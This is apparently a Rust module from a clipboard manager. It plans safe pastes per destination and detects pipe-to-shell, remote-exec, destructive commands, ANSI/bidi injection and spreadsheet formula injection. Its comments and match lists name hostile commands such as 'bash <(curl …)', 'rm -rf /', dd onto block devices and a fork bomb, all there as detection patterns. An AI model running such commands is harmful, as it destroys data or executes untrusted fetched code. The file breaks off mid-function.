//! Smart-paste planning (Clipboard Leap-9): the decision
//! layer between "this text is in history" and "this text is
//! about to land somewhere".
//!
//! Earlier leaps covered storing, searching, transforming,
//! format negotiation (`share::negotiate_format` picks a
//! representation) and reporting. None answered the safety
//! questions that arise at paste time: will this multi-line
//! snippet execute in a terminal, inject a formula into a
//! spreadsheet, break out of a Markdown table, carry tracking
//! parameters into a chat, or smuggle bidi/ANSI spoofing into
//! code? This module plans a paste per destination — what to
//! paste instead, what changed, and what to warn about — for
//! one entry or a sequence of entries. Plans are pure:
//! nothing here mutates history or the clipboard.
//!
//! Privacy: sensitive entries (effective sensitivity,
//! re-detected from the text, never the stored flag alone)
//! are refused by the single-entry surface and withheld from
//! sequences; a plan whose suggested text would look
//! sensitive is blocked rather than returned.

use crate::model::{looks_sensitive, Entry};

/// Largest text a paste plan or diff will examine.
pub const MAX_PASTE_BYTES: usize = 1024 * 1024;
/// Entries in one paste sequence.
pub const MAX_SEQUENCE_ENTRIES: usize = 100;

// ---------------------------------------------------------------------
// Smart paste planning
// ---------------------------------------------------------------------

/// Where the clipboard content is about to land. The risks of
/// the same text differ completely by destination, which is
/// the whole point of planning instead of blind pasting.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PasteTarget {
    PlainText,
    Markdown,
    Html,
    Code,
    Spreadsheet,
    Terminal,
    AddressBar,
    SearchBox,
    ChatMessage,
    EmailBody,
}

impl PasteTarget {
    pub const ALL: [PasteTarget; 10] = [
        PasteTarget::PlainText,
        PasteTarget::Markdown,
        PasteTarget::Html,
        PasteTarget::Code,
        PasteTarget::Spreadsheet,
        PasteTarget::Terminal,
        PasteTarget::AddressBar,
        PasteTarget::SearchBox,
        PasteTarget::ChatMessage,
        PasteTarget::EmailBody,
    ];

    pub fn label(self) -> &'static str {
        match self {
            PasteTarget::PlainText => "plain text",
            PasteTarget::Markdown => "Markdown",
            PasteTarget::Html => "HTML",
            PasteTarget::Code => "code editor",
            PasteTarget::Spreadsheet => "spreadsheet",
            PasteTarget::Terminal => "terminal",
            PasteTarget::AddressBar => "address bar",
            PasteTarget::SearchBox => "search box",
            PasteTarget::ChatMessage => "chat message",
            PasteTarget::EmailBody => "email body",
        }
    }

    pub fn token(self) -> &'static str {
        match self {
            PasteTarget::PlainText => "plain",
            PasteTarget::Markdown => "markdown",
            PasteTarget::Html => "html",
            PasteTarget::Code => "code",
            PasteTarget::Spreadsheet => "spreadsheet",
            PasteTarget::Terminal => "terminal",
            PasteTarget::AddressBar => "address-bar",
            PasteTarget::SearchBox => "search",
            PasteTarget::ChatMessage => "chat",
            PasteTarget::EmailBody => "email",
        }
    }

    pub fn from_token(token: &str) -> Option<PasteTarget> {
        match token.trim().to_ascii_lowercase().as_str() {
            "plain" | "text" => Some(PasteTarget::PlainText),
            "markdown" | "md" => Some(PasteTarget::Markdown),
            "html" => Some(PasteTarget::Html),
            "code" => Some(PasteTarget::Code),
            "spreadsheet" | "sheet" | "csv" => Some(PasteTarget::Spreadsheet),
            "terminal" | "shell" => Some(PasteTarget::Terminal),
            "address-bar" | "url" | "address" => Some(PasteTarget::AddressBar),
            "search" => Some(PasteTarget::SearchBox),
            "chat" => Some(PasteTarget::ChatMessage),
            "email" | "mail" => Some(PasteTarget::EmailBody),
            _ => None,
        }
    }

    /// Destinations that accept one line only; embedded line
    /// breaks there submit, truncate or mangle.
    pub fn is_single_line(self) -> bool {
        matches!(
            self,
            PasteTarget::AddressBar | PasteTarget::SearchBox | PasteTarget::ChatMessage
        )
    }
}

/// How much attention a paste plan needs before proceeding.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum PasteRisk {
    Low,
    Medium,
    High,
    Blocked,
}

impl PasteRisk {
    pub fn label(self) -> &'static str {
        match self {
            PasteRisk::Low => "low",
            PasteRisk::Medium => "medium",
            PasteRisk::High => "high",
            PasteRisk::Blocked => "blocked",
        }
    }
}

/// One thing the user should know before pasting.
/// Hand-written `Debug`: payload text must never ride a
/// `{:?}` into logs (proof rounds 10-12). Counts only.
impl std::fmt::Debug for PasteWarning {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("PasteWarning")
            .field("code", &self.code)
            .field("message_bytes", &self.message.len())
            .field("risk", &self.risk)
            .finish()
    }
}

#[derive(Clone, PartialEq, Eq)]
pub struct PasteWarning {
    /// Stable machine-readable code for UI/tests.
    pub code: &'static str,
    pub message: String,
    pub risk: PasteRisk,
}

/// A paste plan: what to paste instead, what changed, and
/// what to warn about. `suggested_text` is empty when the
/// plan is blocked.
/// Hand-written `Debug`: payload text must never ride a
/// `{:?}` into logs (proof rounds 10-12). Counts only.
impl std::fmt::Debug for PastePlan {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("PastePlan")
            .field("target", &self.target)
            .field("original_chars", &self.original_chars)
            .field("original_lines", &self.original_lines)
            .field("suggested_bytes", &self.suggested_text.len())
            .field("changed", &self.changed)
            .field("risk", &self.risk)
            .field("warnings", &self.warnings.len())
            .field("steps", &self.steps)
            .finish()
    }
}

#[derive(Clone, PartialEq, Eq)]
pub struct PastePlan {
    pub target: PasteTarget,
    pub original_chars: usize,
    pub original_lines: usize,
    pub suggested_text: String,
    pub changed: bool,
    pub risk: PasteRisk,
    pub warnings: Vec<PasteWarning>,
    /// Names of adjustments applied to reach the suggestion.
    pub steps: Vec<&'static str>,
}

impl PastePlan {
    pub fn summary(&self) -> String {
        format!(
            "paste into {}: {} risk, {} warning(s){}",
            self.target.label(),
            self.risk.label(),
            self.warnings.len(),
            if self.changed {
                ", adjusted text suggested"
            } else {
                ""
            }
        )
    }

    fn warn(&mut self, code: &'static str, message: String, risk: PasteRisk) {
        if risk > self.risk {
            self.risk = risk;
        }
        self.warnings.push(PasteWarning {
            code,
            message,
            risk,
        });
    }

    fn step(&mut self, name: &'static str) {
        if !self.steps.contains(&name) {
            self.steps.push(name);
        }
    }
}

fn is_bidi_or_format(c: char) -> bool {
    matches!(
        c,
        '\u{200b}'..='\u{200f}'
            | '\u{202a}'..='\u{202e}'
            | '\u{2060}'..='\u{2064}'
            | '\u{2066}'..='\u{2069}'
            | '\u{61c}'
            | '\u{feff}'
            | '\u{00ad}'
    )
}

/// Remove ANSI/CSI escape sequences. Returns the cleaned text
/// and how many sequences were removed.
pub fn strip_ansi_escapes(text: &str) -> (String, usize) {
    let mut out = String::with_capacity(text.len());
    let mut removed = 0usize;
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' {
            removed += 1;
            match chars.peek() {
                Some('[') => {
                    chars.next();
                    // CSI: parameter/intermediate bytes, then a
                    // final byte in @..=~.
                    for next in chars.by_ref() {
                        if ('@'..='~').contains(&next) {
                            break;
                        }
                    }
                }
                Some(']' | 'P' | 'X' | '^' | '_') => {
                    chars.next();
                    // OSC/DCS/SOS/PM/APC string sequences:
                    // until BEL or ST (ESC \). The payload
                    // is terminal-directed data, never text
                    // to keep in the cleaned output.
                    let mut prev = '\0';
                    for next in chars.by_ref() {
                        if next == '\u{7}' || (prev == '\u{1b}' && next == '\\') {
                            break;
                        }
                        prev = next;
                    }
                }
                _ => {
                    // Two-byte escape; drop the following byte too.
                    chars.next();
                }
            }
        } else {
            out.push(c);
        }
    }
    (out, removed)
}

/// Tracking query parameters stripped from shared URLs.
const TRACKING_PARAMS: &[&str] = &[
    "utm_source",
    "utm_medium",
    "utm_campaign",
    "utm_term",
    "utm_content",
    "fbclid",
    "gclid",
    "dclid",
    "msclkid",
    "mc_cid",
    "mc_eid",
    "igshid",
    "_hsenc",
    "_hsmi",
    "vero_id",
    "wickedid",
];

/// Strip known tracking parameters from a URL, preserving
/// meaningful parameters, order and fragment. Returns the
/// cleaned URL and the parameter names removed. Non-URL text
/// is returned unchanged with no removals.
pub fn strip_tracking_params(url: &str) -> (String, Vec<String>) {
    let trimmed = url.trim();
    let Some((before_fragment, fragment)) = trimmed
        .split_once('#')
        .map(|(a, b)| (a, Some(b)))
        .or(Some((trimmed, None)))
    else {
        return (url.to_string(), Vec::new());
    };
    let Some((base, query)) = before_fragment.split_once('?') else {
        return (url.to_string(), Vec::new());
    };
    if !base.contains("://") {
        return (url.to_string(), Vec::new());
    }
    let mut kept: Vec<&str> = Vec::new();
    let mut removed: Vec<String> = Vec::new();
    for pair in query.split('&') {
        if pair.is_empty() {
            continue;
        }
        let name = pair.split('=').next().unwrap_or(pair);
        if TRACKING_PARAMS.iter().any(|p| p.eq_ignore_ascii_case(name)) {
            removed.push(name.to_ascii_lowercase());
        } else {
            kept.push(pair);
        }
    }
    if removed.is_empty() {
        return (url.to_string(), removed);
    }
    let mut out = base.to_string();
    if !kept.is_empty() {
        out.push('?');
        out.push_str(&kept.join("&"));
    }
    if let Some(fragment) = fragment {
        out.push('#');
        out.push_str(fragment);
    }
    (out, removed)
}

fn escape_html(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            _ => out.push(c),
        }
    }
    out
}

/// Is this command word (possibly path-qualified,
/// `/usr/bin/python3.11`) a shell/interpreter that would
/// execute whatever arrives on stdin? Versioned
/// interpreter names (`python3.11`, `ruby3.2`, `php8.2`)
/// count; a bare stem glued to prose does not.
fn is_shell_word(word: &str) -> bool {
    let base = word
        .trim_matches(|c| matches!(c, '"' | '\'' | '`' | '(' | ')' | ';' | '&'))
        .rsplit('/')
        .next()
        .unwrap_or("");
    is_shell_base(base)
}

/// Is `base` (already reduced to the final path
/// component, with no trimming left to apply) a
/// shell/interpreter name?
fn is_shell_base(base: &str) -> bool {
    const SHELLS: &[&str] = &[
        "sh",
        "bash",
        "zsh",
        "dash",
        "ash",
        "ksh",
        "mksh",
        "csh",
        "tcsh",
        "fish",
        "yash",
        "elvish",
        "nu",
        "nushell",
        "xonsh",
        "pwsh",
        "powershell",
        "python",
        "python3",
        "perl",
        "ruby",
        "node",
        "deno",
        "bun",
        "php",
        "lua",
        "tclsh",
        "wish",
        "Rscript",
        "groovy",
        "hush",
    ];
    if SHELLS.contains(&base) {
        return true;
    }
    // Versioned interpreter: stem + digit-led version.
    ["python", "ruby", "perl", "php", "node", "lua", "tclsh"]
        .iter()
        .any(|stem| {
            base.strip_prefix(stem).is_some_and(|version| {
                version.starts_with(|c: char| c.is_ascii_digit())
                    && version.chars().all(|c| c.is_ascii_digit() || c == '.')
            })
        })
}

/// Command-position words of `rest`, with wrapper
/// prefixes peeled: `sudo`/`env`/`command`/`busybox`
/// (plus their flags and `VAR=value` assignments) do not
/// change what ultimately executes the piped input, so
/// `| sudo -E bash`, `| env FOO=1 bash`,
/// `| command bash` and `| busybox sh` all resolve to
/// the shell. Returns the first real command word.
fn piped_command(rest: &str) -> Option<&str> {
    let mut words = rest.split_whitespace().peekable();
    // Bounded peeling: wrappers nest only so deep.
    for _ in 0..8 {
        let word = words.next()?;
        let base = word
            .trim_matches(|c| matches!(c, '"' | '\'' | '`' | '(' | ')' | ';' | '&'))
            .rsplit('/')
            .next()
            .unwrap_or("");
        match base {
            "sudo" | "env" | "command" | "exec" | "nohup" => {
                // Skip flags (and the argument of flags
                // that take one) and assignments.
                while let Some(next) = words.peek() {
                    let next = *next;
                    if next == "--" {
                        words.next();
                        break;
                    } else if next.starts_with('-') && next.len() > 1 {
                        // `command -v`/`-V` only looks the
                        // command up; nothing executes.
                        if base == "command"
                            && (next.contains('v') || next.contains('V'))
                            && !next.starts_with("--")
                        {
                            return None;
                        }
                        words.next();
                        // Flags taking a separate argument:
                        // sudo -u user, env -u NAME, …
                        if matches!(
                            next,
                            "-u" | "-g"
                                | "-p"
                                | "-h"
                                | "-C"
                                | "-T"
                                | "-D"
                                | "--user"
                                | "--group"
                                | "--prompt"
                                | "--host"
                                | "--chdir"
                                | "--unset"
                        ) {
                            words.next();
                        }
                    } else if next.contains('=')
                        && next.split('=').next().is_some_and(|name| {
                            !name.is_empty()
                                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                        })
                    {
                        words.next();
                    } else {
                        break;
                    }
                }
            }
            // `busybox sh`: the applet name is the command.
            "busybox" => return words.next(),
            _ => {
                // A leading `VAR=value` assignment prefix
                // (`| FOO=1 bash`) is not the command.
                if word.contains('=')
                    && word.split('=').next().is_some_and(|name| {
                        !name.is_empty()
                            && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                    })
                {
                    continue;
                }
                return Some(word);
            }
        }
    }
    None
}

/// True when text pipes into a shell/interpreter:
/// `| sh`, `|  sh`, `|\tsh`, `| /bin/sh`, `| zsh`,
/// `| python3`, `| sudo bash`, `| env bash`,
/// `| pwsh`, `| busybox sh`. Substring checks missed
/// every spacing/path/interpreter variant. `||` (logical
/// or) is not a pipe. Remote-exec forms without a pipe
/// (`bash <(curl …)`, `eval "$(curl …)"`) count too:
/// the warning is about executing fetched code, and the
/// pipe is only one spelling of it.
fn pipes_to_shell(text: &str) -> bool {
    let bytes = text.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] != b'|' {
            i += 1;
            continue;
        }
        if bytes.get(i + 1) == Some(&b'|') {
            i += 2;
            continue;
        }
        if let Some(command) = piped_command(&text[i + 1..]) {
            if is_shell_word(command) {
                return true;
            }
        }
        i += 1;
    }
    remote_exec(text)
}

/// `bash <(curl …)`, `source <(wget …)`,
/// `eval "$(curl …)"`, `sh -c "$(curl …)"`: fetched
/// output handed straight to a shell. A plain
/// `echo "$(curl …)"` or `diff <(curl …) <(curl …)`
/// fetches without executing and does not count.
fn remote_exec(text: &str) -> bool {
    for (marker, process) in [("<(", true), ("$(", false), ("`", false)] {
        let mut from = 0;
        while let Some(at) = text[from..].find(marker) {
            let at = from + at;
            let inside = &text[at + marker.len()..];
            // The substitution must fetch: curl/wget as a
            // command word inside it.
            let fetches = inside
                .split(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '/' | '-' | '_')))
                .take(8)
                .any(|w| matches!(w.rsplit('/').next(), Some("curl" | "wget")));
            if fetches {
                // What precedes it on the same line decides
                // whether the fetched text executes. Only
                // shell/eval/-c/source presence matters and
                // wrappers sit near the marker, so scan
                // backwards over at most 16 words instead
                // of collecting the whole line prefix per
                // occurrence (quadratic on a repeated
                // fetching substitution at the paste cap).
                // Words alone do not bound the scan: one
                // spaceless giant word (dense markers with
                // no whitespace, e.g. "`curl" repeated to
                // the paste cap) walks to offset 0 for
                // every marker. Also bound the bytes
                // scanned backwards to a fixed window
                // ending at the marker, cut at a char
                // boundary. 1024 bytes is generous for a
                // real wrapper prefix — a shell path,
                // flags, assignments and the substitution
                // itself sit well inside it, and the
                // 16-word bound already gives up on
                // wrappers further back than that — while
                // keeping the per-marker cost constant, so
                // the whole scan stays linear-ish in the
                // input size. The tradeoff: a wrapper
                // separated from the marker by more than
                // the window (a >1 KiB intervening word or
                // whitespace run on the same line) is no
                // longer seen. A word cut by the window is
                // never treated as a complete word, so
                // truncation cannot invent an eval/source/
                // -c match; it still counts as a shell
                // when its final path component is one,
                // which is exact for a suffix (the part
                // before the last '/' is discarded by
                // is_shell_word anyway), so even a shell
                // path longer than the window is caught.
                // Byte-fast backward step: ASCII whitespace
                // is the hot path; a non-ASCII byte decodes
                // the exact previous char.
                const MAX_BACKSCAN_BYTES: usize = 1024;
                let bytes = text.as_bytes();
                let mut floor = at.saturating_sub(MAX_BACKSCAN_BYTES);
                while floor < at && !text.is_char_boundary(floor) {
                    floor += 1;
                }
                let mut before: [&str; 16] = [""; 16];
                let mut count = 0usize;
                let mut cut_word_is_shell = false;
                let mut end = at;
                'words: while count < before.len() {
                    // Skip whitespace backwards, never
                    // crossing a newline or the byte floor.
                    while end > floor {
                        match bytes[end - 1] {
                            b'\n' => break 'words,
                            b' ' | b'\t' | b'\r' | 0x0b | 0x0c => end -= 1,
                            byte if byte >= 0x80 => {
                                let prev = text[..end].chars().next_back().unwrap_or(' ');
                                if !prev.is_whitespace() {
                                    break;
                                }
                                end -= prev.len_utf8();
                            }
                            _ => break,
                        }
                    }
                    if end == floor {
                        break;
                    }
                    let mut start = end;
                    while start > floor {
                        match bytes[start - 1] {
                            b'\n' | b' ' | b'\t' | b'\r' | 0x0b | 0x0c => break,
                            byte if byte >= 0x80 => {
                                let prev = text[..start].chars().next_back().unwrap_or(' ');
                                if prev.is_whitespace() {
                                    break;
                                }
                                start -= prev.len_utf8();
                            }
                            _ => start -= 1,
                        }
                    }
                    if start == floor && floor > 0 {
                        // The word may continue before the
                        // window. It is complete only when
                        // the char before the floor is
                        // whitespace (or a newline).
                        let prev = text[..floor].chars().next_back().unwrap_or(' ');
                        if !prev.is_whitespace() {
                            let cut = text[start..end].trim_end_matches(|c| {
                                matches!(c, '"' | '\'' | '`' | '(' | ')' | ';' | '&')
                            });
                            cut_word_is_shell = cut
                                .rfind('/')
                                .is_some_and(|slash| is_shell_base(&cut[slash + 1..]));
                            break;
                        }
                    }
                    before[count] = &text[start..end];
                    count += 1;
                    end = start;
                }
                let before = &before[..count];
                let has_shell = cut_word_is_shell || before.iter().any(|w| is_shell_word(w));
                let executes = if process {
                    has_shell || before.iter().any(|w| matches!(*w, "source" | "."))
                } else {
                    before.iter().any(|w| *w == "eval")
                        || (has_shell && before.iter().any(|w| *w == "-c"))
                };
                if executes {
                    return true;
                }
            }
            from = at + marker.len();
        }
    }
    false
}

/// Plan a paste of caller-held text into `target`. Sensitive-
/// looking text is blocked (empty suggestion), never planned
/// around: the safe answer for a secret is "do not paste it
/// here", not a reshaped secret.
/// Destructive terminal commands that must never paste
/// silently: recursive force-delete of a system/root path,
/// writing/formatting a block device, recursive world-
/// writable chmod, and the classic fork bomb. Ordinary
/// file operations (`rm file.txt`, `dd` between image
/// files, `chmod 644`) stay quiet.
fn destructive_command(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    if lower.contains(":(){") || lower.contains(":|:&") {
        return true;
    }
    // Redirect onto a block device (`> /dev/sda`), never
    // /dev/null and friends.
    for marker in ["> /dev/", ">/dev/", ">> /dev/", ">>/dev/"] {
        for (pos, _) in lower.match_indices(marker) {
            let rest = &lower[pos + marker.len()..];
            let device: String = rest
                .chars()
                .take_while(|c| c.is_ascii_alphanumeric())
                .collect();
            if device.starts_with("sd")
                || device.starts_with("hd")
                || device.starts_with("nvme")
                || device.starts_with("vd")
                || device.starts_with("xvd")
                || device.starts_with("mmcblk")
                || device.starts_with("disk")
            {
                return true;
            }
        }
    }
    for segment in lower.split([';', '&', '|', '\n']) {
        let words: Vec<&str> = segment.split_whitespace().collect();
        // Peel wrappers so `sudo rm -rf /` still counts.
        let start = words
            .iter()
            .position(|w| !matches!(*w, "sudo" | "command" | "env" | "nohup" | "exec"))
            .unwrap_or(words.len());
        let words = &words[start..];
        let Some((&cmd, args)) = words.split_first() else {
            continue;
        };
        let cmd = cmd.rsplit('/').next().unwrap_or(cmd);
        let has_flag = |short: char, long: &str| {
            args.iter().any(|a| {
                *a == long
                    || (a.starts_with('-')
                        && !a.starts_with("--")
                        && a[1..].chars().any(|c| c == short))
            })
        };
        match cmd {
            "rm" => {
                if has_flag('r', "--recursive") && has_flag('f', "--force") {
                    let system_target = args.iter().any(|a| {
                        matches!(
                            *a,
                            "/" | "/*"
                                | "~"
                                | "~/"
                                | "$home"
                                | "."
                                | "./"
                                | "/etc"
                                | "/usr"
                                | "/var"
                                | "/home"
                                | "/boot"
                                | "/bin"
                                | "/sbin"
                                | "/lib"
                                | "/lib64"
                                | "/opt"
                                | "/root"
                                | "/sys"
                                | "/proc"
                                | "/dev"
                        ) || a.starts_with("/etc/")
                            || a.starts_with("/usr/")
                            || a.starts_with("/var/")
                            || a.starts_with("/home/")
                            || a.starts_with("/boot/")
                    });
                    if system_target {
                        return true;
                    }
                }
            }
            "dd" => {
                if args.iter().any(|a| {
                    a.strip_prefix("of=/dev/").is_some_and(|device| {
                        !matches!(device, "null" | "zero" | "full" | "stdout" | "stderr")
                    })
                }) {
                    return true;
                }
            }
            "mkfs" | "wipefs" | "blkdiscard" | "shred" | "fdisk" | "sfdisk" | "parted"
            | "cryptsetup" => {
                if cmd.starts_with("mkfs") || args.iter().any(|a| a.starts_with("/dev/")) {
                    return true;
                }
            }
            "chmod" => {
                if has_flag('r', "--recursive")
                    && args
                        .iter()
                        .any(|a| matches!(*a, "777" | "0777" | "a+rwx" | "ugo+rwx"))
                {
                    return true;
                }
            }
            _ if cmd.starts_with("mkfs.") || cmd.starts_with("mkfs-") => return true,
            _ => {}
        }
    }
    false
}

pub fn plan_paste_text(text: &str, target: PasteTarget) -> Result<PastePlan, String> {
    if text.len() > MAX_PASTE_BYTES {
        return Err(format!(
            "paste input is {} bytes; the limit is {MAX_PASTE_BYTES}",
            text.len()
        ));
    }
    let mut plan = PastePlan {
        target,
        original_chars: text.chars().count(),
        original_lines: text.lines().count().max(1),
        suggested_text: String::new(),
        changed: false,
        risk: PasteRisk::Low,
        warnings: Vec::new(),
        steps: Vec::new(),
    };
    if looks_sensitive(text) {
        plan.warn(
            "sensitive-content",
            "content looks sensitive; paste is blocked rather than reshaped".into(),
            PasteRisk::Blocked,
        );
        plan.changed = true;
        return Ok(plan);
    }
    if text.trim().is_empty() {
        plan.warn(
            "empty",
            "content is empty or whitespace only".into(),
            PasteRisk::Medium,
        );
    }

    let mut work = text.to_string();

    // Invisible formatting characters can reorder or hide
    // text at the destination (Trojan-source style); they
    // have no legitimate paste use in any target here.
    let format_chars = work.chars().filter(|c| is_bidi_or_format(*c)).count();
    if format_chars > 0 {
        work = work.chars().filter(|c| !is_bidi_or_format(*c)).collect();
        plan.step("strip-bidi-and-format-controls");
        plan.warn(
            "format-controls",
            format!("{format_chars} invisible formatting/bidi character(s) removed"),
            PasteRisk::High,
        );
    }

    // Terminal control injection: a bracketed-paste
    // terminator ends the paste early so the rest executes
    // as typed input, and OSC 52 writes the clipboard.
    // Plain colour codes are only ansi-escapes below.
    if work.contains("\u{1b}[201~") || work.contains("\u{1b}[200~") || work.contains("\u{1b}]52;") {
        plan.warn(
            "terminal-control-injection",
            "content carries a bracketed-paste terminator or OSC 52 clipboard sequence".into(),
            PasteRisk::High,
        );
    }

    // ANSI escapes: meaningful only in a terminal, and even
    // there pasted escapes can spoof prompts or set titles.
    if work.contains('\u{1b}') {
        let (cleaned, removed) = strip_ansi_escapes(&work);
        work = cleaned;
        plan.step("strip-ansi-escapes");
        plan.warn(
            "ansi-escapes",
            format!("{removed} ANSI escape sequence(s) removed"),
            if target == PasteTarget::Terminal {
                PasteRisk::High
            } else {
                PasteRisk::Medium
            },
        );
    }

    // Other control characters (keeping tab and line breaks).
    let controls = work
        .chars()
        .filter(|c| c.is_control() && !matches!(c, '\n' | '\r' | '\t'))
        .count();
    if controls > 0 {
        work = work
            .chars()
            .filter(|c| !c.is_control() || matches!(c, '\n' | '\r' | '\t'))
            .collect();
        plan.step("strip-control-characters");
        plan.warn(
            "control-characters",
            format!("{controls} control character(s) removed"),
            PasteRisk::Medium,
        );
    }

    // Line-ending normalisation everywhere except a raw
    // spreadsheet paste, where CRLF inside quoted cells is
    // data the destination already understands.
    if work.contains('\r') {
        work = work.replace("\r\n", "\n").replace('\r', "\n");
        plan.step("normalize-line-endings");
    }

    let trimmed = work.trim().to_string();
    let single_url = !trimmed.contains(char::is_whitespace)
        && (trimmed.starts_with("https://") || trimmed.starts_with("http://"));

    // Tracking parameters: warn everywhere a link is shared,
    // strip where the destination is a link surface.
    if single_url {
        let (cleaned, removed) = strip_tracking_params(&trimmed);
        if !removed.is_empty() {
            plan.warn(
                "tracking-parameters",
                format!("URL carries tracking parameter(s): {}", removed.join(", ")),
                PasteRisk::Medium,
            );
            if matches!(
                target,
                PasteTarget::AddressBar | PasteTarget::ChatMessage | PasteTarget::Markdown
            ) {
                work = cleaned;
                plan.step("strip-tracking-parameters");
            }
        }
    }

    match target {
        PasteTarget::Terminal => {
            if work.ends_with('\n') {
                work = work.trim_end_matches('\n').to_string();
                plan.step("strip-trailing-newline");
                plan.warn(
                    "trailing-newline-executes",
                    "trailing newline removed; it would execute the pasted command immediately"
                        .into(),
                    PasteRisk::High,
                );
            }
            let lines = work.lines().count();
            if lines > 1 {
                plan.warn(
                    "multiline-terminal",
                    format!("{lines} lines: each line break may execute a command in the terminal"),
                    PasteRisk::High,
                );
            }
            if work.contains("sudo ") || work.trim_start().starts_with("sudo") {
                plan.warn(
                    "privileged-command",
                    "pasted text contains a sudo command; check it before running".into(),
                    PasteRisk::High,
                );
            }
            if pipes_to_shell(&work) {
                plan.warn(
                    "pipe-to-shell",
                    "pasted text pipes into a shell; check the source before running".into(),
                    PasteRisk::High,
                );
            }
            if destructive_command(&work) {
                plan.warn(
                    "destructive-command",
                    "pasted text contains a destructive command (recursive force-delete of a system path, disk overwrite/format, or fork bomb); check it before running"
                        .into(),
                    PasteRisk::High,
                );
            }
        }
        PasteTarget::Spreadsheet => {
            // Formula injection: a cell whose first character
            // is one of = + - @ | % is evaluated by common
            // spreadsheets. Prefix such cells with an
            // apostrophe, the conventional text marker.
            let mut injected = 0usize;
            let mut out_lines: Vec<String> = Vec::new();
            for line in work.split('\n') {
                let mut cells: Vec<String> = Vec::new();
                for cell in line.split('\t') {
                    let lead = cell.trim_start();
                    if lead.starts_with(['=', '+', '-', '@', '|', '%'])
                        && lead.len() > 1
                        && !lead[1..].chars().next().is_some_and(|c| c.is_ascii_digit())
                    {
                        injected += 1;
                        cells.push(format!("'{cell}"));
                    } else if lead.starts_with(['=', '@', '|'])
                        || (lead.starts_with(['+', '-'])
                            && (lead[1..].chars().any(|c| c.is_ascii_alphabetic())
                                // Signed arithmetic (`+2+2`,
                                // `-2*3`) is a formula too;
                                // a plain signed number
                                // (`-42`, `+3.14`) is not.
                                || lead[1..]
                                    .trim_start_matches(|c: char| {
                                        c.is_ascii_digit() || c == '.'
                                    })
                                    .starts_with(['+', '-', '*', '/', '^', '(', '%'])))
                    {
                        injected += 1;
                        cells.push(format!("'{cell}"));
                    } else {
                        cells.push(cell.to_string());
                    }
                }
                out_lines.push(cells.join("\t"));
            }
            if injected > 0 {
                work = out_lines.join("\n");
                plan.step("neutralize-formula-cells");
                plan.warn(
                    "formula-injection",
                    format!("{injected} cell(s) would be evaluated as formulas; marked as text"),
                    PasteRisk::High,
                );
            }
        }
        PasteTarget::Markdown => {
            if single_url {
                let host = work
                    .trim()
                    .split("://")
                    .nth(1)
                    .unwrap_or("")
                    .split(['/', '?', '#'])
                    .next()
                    .unwrap_or("")
                    .to_string();
                let label = if host.is_empty() {
                    "link".to_string()
                } else {
                    host
                };
                // Percent-encode destination-breaking
                // characters: a URL carrying `)[evil](…)`
                // must not inject a second link.
                let dest: String = work
                    .trim()
                    .chars()
                    .map(|c| match c {
                        '(' => "%28".to_string(),
                        ')' => "%29".to_string(),
                        '[' => "%5B".to_string(),
                        ']' => "%5D".to_string(),
                        '<' => "%3C".to_string(),
                        '>' => "%3E".to_string(),
                        '"' => "%22".to_string(),
                        '\'' => "%27".to_string(),
                        ' ' => "%20".to_string(),
                        c => c.to_string(),
                    })
                    .collect();
                work = format!("[{label}]({dest})");
                plan.step("url-to-markdown-link");
            } else if work.lines().count() > 1 && work.contains('|') {
                // Pipes in prose break Markdown tables; escape
                // them when the paste is multi-line text.
                work = work.replace('|', "\\|");
                plan.step("escape-markdown-pipes");
                plan.warn(
                    "markdown-pipes",
                    "pipes escaped so the paste cannot break a Markdown table".into(),
                    PasteRisk::Low,
                );
            }
        }
        PasteTarget::Html => {
            if work.contains('<') || work.contains('&') {
                plan.warn(
                    "html-escaped",
                    "markup characters escaped; pasted as text, not HTML".into(),
                    PasteRisk::Medium,
                );
            }
            let paragraphs: Vec<String> = work
                .split("\n\n")
                .map(|para| {
                    format!(
                        "<p>{}</p>",
                        escape_html(para.trim()).replace('\n', "<br>\n")
                    )
                })
                .filter(|para| para != "<p></p>")
                .collect();
            work = paragraphs.join("\n");
            plan.step("text-to-html-paragraphs");
        }
        PasteTarget::Code => {
            let has_tabs = work.lines().any(|l| l.starts_with('\t'));
            let has_spaces = work.lines().any(|l| l.starts_with("  "));
            if has_tabs && has_spaces {
                plan.warn(
                    "mixed-indentation",
                    "indentation mixes tabs and spaces".into(),
                    PasteRisk::Low,
                );
            }
            let stripped: Vec<&str> = work.lines().map(|l| l.trim_end()).collect();
            let mut joined = stripped.join("\n");
            if !joined.is_empty() && !joined.ends_with('\n') {
                joined.push('\n');
            }
            if joined != work {
                plan.step("trim-trailing-whitespace");
            }
            work = joined;
        }
        PasteTarget::EmailBody => {
            let long_lines = work.lines().filter(|l| l.chars().count() > 998).count();
            if long_lines > 0 {
                plan.warn(
                    "overlong-lines",
                    format!("{long_lines} line(s) exceed the 998-character mail limit"),
                    PasteRisk::Medium,
                );
            }
            let stripped: Vec<&str> = work.lines().map(|l| l.trim_end()).collect();
            work = stripped.join("\n");
        }
        PasteTarget::AddressBar | PasteTarget::SearchBox | PasteTarget::ChatMessage => {
            if work.contains('\n') {
                work = work
                    .split('\n')
                    .map(str::trim)
                    .filter(|l| !l.is_empty())
                    .collect::<Vec<_>>()
                    .join(" ");
                plan.step("collapse-to-one-line");
                plan.warn(
                    "multiline-single-line-target",
                    format!("line breaks collapsed; {} accepts one line", target.label()),
                    PasteRisk::Medium,
                );
            }
            work = work.trim().to_string();
            if target == PasteTarget::AddressBar && work.contains(char::is_whitespace) {
                plan.warn(
                    "spaces-in-address",
                    "text contains spaces; the browser will treat it as a search".into(),
                    PasteRisk::Low,
                );
            }
        }
